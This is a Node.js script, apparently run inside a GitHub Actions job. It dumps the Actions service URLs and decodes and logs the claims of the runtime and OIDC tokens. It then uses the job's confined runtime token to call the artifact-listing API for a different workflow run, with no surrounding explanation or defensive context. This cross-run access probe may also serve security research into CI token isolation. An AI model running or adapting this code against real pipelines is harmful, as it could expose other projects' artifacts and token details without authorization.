const names = ["ACTIONS_RUNTIME_TOKEN", "ACTIONS_ID_TOKEN_REQUEST_TOKEN"];
const urls = ["ACTIONS_RESULTS_URL", "ACTIONS_CACHE_URL", "ACTIONS_CACHE_SERVICE_V2", "ACTIONS_ID_TOKEN_REQUEST_URL", "ACTIONS_RUNTIME_URL"];
for (const u of urls) console.log("URL " + u + "=" + (process.env[u] || "ABSENT"));
for (const n of names) {
  const v = process.env[n];
  if (!v) { console.log(n + " = ABSENT"); continue; }
  const parts = v.split(".");
  if (parts.length < 2) { console.log(n + " = not a JWT"); continue; }
  let claims;
  try { claims = JSON.parse(Buffer.from(parts[1], "base64url").toString("utf8")); }
  catch (e) { console.log(n + " decode failed " + e.message); continue; }
  console.log("== claims of " + n);
  for (const [k, val] of Object.entries(claims)) {
    const s = typeof val === "string" ? val : JSON.stringify(val);
    console.log("   " + k + " = " + s);
  }
}

// tenta alcancar os resultados de OUTRO run com o token confinado deste job
const results = process.env.ACTIONS_RESULTS_URL;
const rt = process.env.ACTIONS_RUNTIME_TOKEN;
const target = process.env.TARGET_PLAN;
const targetJob = process.env.TARGET_JOB;
async function call(label, plan, job) {
  const url = results + "twirp/github.actions.results.api.v1.ArtifactService/ListArtifacts";
  const body = JSON.stringify({ workflow_run_backend_id: plan, workflow_job_run_backend_id: job });
  const r = await fetch(url, { method: "POST", headers: { Authorization: "Bearer " + rt, "Content-Type": "application/json" }, body });
  const t = await r.text();
  console.log("XRUN " + label + " plan=" + plan + " -> " + r.status + " | " + t.slice(0, 300));
}
(async () => {
  if (!results || !rt) { console.log("XRUN sem canal"); return; }
  const myPlan = process.env.GITHUB_RUN_ID;
  console.log("XRUN own-run-id=" + myPlan);
  if (target) await call("other", target, targetJob || "00000000-0000-0000-0000-000000000000");
})().catch(e => console.log("XRUN erro " + e.message));
